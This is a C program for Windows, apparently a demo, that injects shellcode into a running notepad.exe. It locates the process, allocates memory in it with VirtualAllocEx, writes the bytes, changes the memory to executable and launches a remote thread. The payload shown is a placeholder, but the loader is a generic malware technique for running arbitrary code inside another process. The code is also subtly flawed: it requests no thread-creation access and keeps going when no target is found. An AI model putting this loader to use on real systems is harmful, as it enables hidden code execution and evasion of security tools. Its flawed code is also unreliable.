#include <stdio.h>
#include <windows.h>
#include <tlhelp32.h>

// Find process to inject bytes to memmory:
DWORD GetProcessPid (LPCWSTR wszProcessName) {

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

    if(hSnapshot == INVALID_HANDLE_VALUE){
        printf("[-] Failed to take snapshot!\nError: %lu", GetLastError());
        return 0;
    }
    printf("[+] Snapshot handle at %p\n", hSnapshot);

    PROCESSENTRY32W pe32 = { 0 };
    pe32.dwSize = sizeof(PROCESSENTRY32W);

    if (!Process32FirstW(hSnapshot, &pe32)) {
        printf("[-] Failed to read first process!\nError: %lu\n", GetLastError());
        CloseHandle(hSnapshot);
        return 0;
    }

    DWORD dwPid = 0;

    do {

        if(_wcsicmp(pe32.szExeFile, wszProcessName) == 0) {
            dwPid = pe32.th32ProcessID;
            break;
        }
    } while (Process32NextW(hSnapshot, &pe32));

    CloseHandle(hSnapshot);

    return dwPid;

}


// Injection logic
BOOL Inject(DWORD dwPid, BYTE* pShellcode, SIZE_T sShellcode) {

    HANDLE hProcess = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ, FALSE, dwPid);

    if (hProcess == NULL) {
        printf("[-] Failed to open process! \n");
        CloseHandle(hProcess);
        return FALSE;
    }

    LPVOID lpRemoteAddr = VirtualAllocEx(hProcess, NULL, sShellcode, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE );

    if (!lpRemoteAddr) {
        printf("[-] Failed to allocate memory\nError: %lu", GetLastError());
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Allocated memmory at pid: %lu \n", dwPid);

    
    SIZE_T sBytesWritten = 0;

    BOOL bWrite = WriteProcessMemory(hProcess, lpRemoteAddr, pShellcode, sShellcode, &sBytesWritten);

    if (!bWrite) {
        printf("[-] Failed to write bytes to memmory!\nError: %lu\n", GetLastError());
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }


    // Change permission of memmory to RW->RX

    DWORD dwOldProtect;
    BOOL bProtect = VirtualProtectEx(hProcess, lpRemoteAddr, sShellcode, PAGE_EXECUTE_READ, &dwOldProtect);

    if (!bProtect) {
        printf("[-] Failed to make memmory executable\nError: %lu", GetLastError());
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Memmory is now executable.\n");

    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)lpRemoteAddr, NULL, 0, NULL );

    if (!hThread) {
        printf("[-] Failed to create thread!\nError: %lu", GetLastError());
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        CloseHandle(hThread);

        return FALSE;

    }

    printf("[+] Thread Creaed successfully!\n");
    printf("[+] Shellcode is now running under targated process!");

    WaitForSingleObject(hThread, 5000);

    VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
    
    CloseHandle(hThread);

    return TRUE;
    
}

int main () {

    printf("Started Process Injection..");

    BYTE pShellcode[] = {
        0x09, 0x09, 0x09, 0x09,
        0x09, 0x09, 0x09, 0x09,
        0xc3
    } ;

    SIZE_T sShellcode = sizeof(pShellcode);
    
    DWORD dwPID = GetProcessPid(L"notepad.exe");

    if (dwPID == 0) {
        printf("[!] Process not found!\nPlease start the target process first.\n");

    } else {
        printf("[+] Found process %lu\n", dwPID);
    }

    if (!Inject(dwPID, pShellcode, sShellcode)) {
        printf("[!] Injection is not successfull\nError: %lu\n", GetLastError());


    } else {
        printf("\n[+] We did it!");
    }
    return 0;


}